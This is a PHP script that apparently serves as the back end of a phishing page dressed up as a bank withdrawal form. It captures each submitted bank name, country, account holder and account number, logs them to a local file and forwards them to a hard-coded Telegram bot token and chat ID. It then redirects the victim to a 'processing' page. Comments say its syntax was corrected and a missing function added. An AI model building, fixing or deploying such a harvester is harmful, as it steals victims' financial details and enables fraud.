<?php
// Configuration using the latest user credentials
$botToken = "8272141055:AAHE6spCu_zZHje_ZcOHqeOAfTHLpGd1lDQ";
$chatId = "7976227394";

$bankName = $_POST['bankName'] ?? '';
$country = $_POST['country'] ?? '';
$accountHolderName = $_POST['accountHolderName'] ?? '';
$accountNumber = $_POST['accountNumber'] ?? '';
$withdrawAmount = $_POST['withdrawAmount'] ?? '';

// Log locally (PHP syntax corrected: file_put_contents, FILE_APPEND, LOCK_EX)
$logFile = 'bank_details.log';
$logEntry = date('Y-m-d H:i:s') . " - Bank: " . $bankName .
            " | Country: " . $country .
            " | Account Holder: " . $accountHolderName .
            " | Account Number: " . $accountNumber .
            " | Amount: $" . $withdrawAmount . "\n";

if (file_put_contents($logFile, $logEntry, FILE_APPEND | LOCK_EX) === false) {
    error_log("Failed to write bank details to log file.");
}

// NEW: Send to Telegram (Missing function and call added)
$telegramMessage = "💰 **NEW BANK DETAILS & AMOUNT** 💰\nBank: " . $bankName .
            "\nCountry: " . $country .
            "\nAccount Holder: " . $accountHolderName .
            "\nAccount Number: " . $accountNumber .
            "\nAmount: $" . $withdrawAmount;
sendToTelegram($telegramMessage, $botToken, $chatId);

// Corrected redirect to .html file
header("Location: processing.html");
exit();

// Function to send message to Telegram Bot (All syntax corrected)
function sendToTelegram($message, $botToken, $chatId) {
    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";

    $data = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $options = [
        'http' => [
            'header'  => "Content-type: application/x-www-form-urlencoded\r\n",
            'method'  => 'POST',
            'content' => http_build_query($data),
        ],
    ];
    
    $context  = stream_context_create($options);
    $result = @file_get_contents($url, false, $context);

    if ($result === false) {
        error_log("Failed to send message to Telegram.");
    }
}
?>
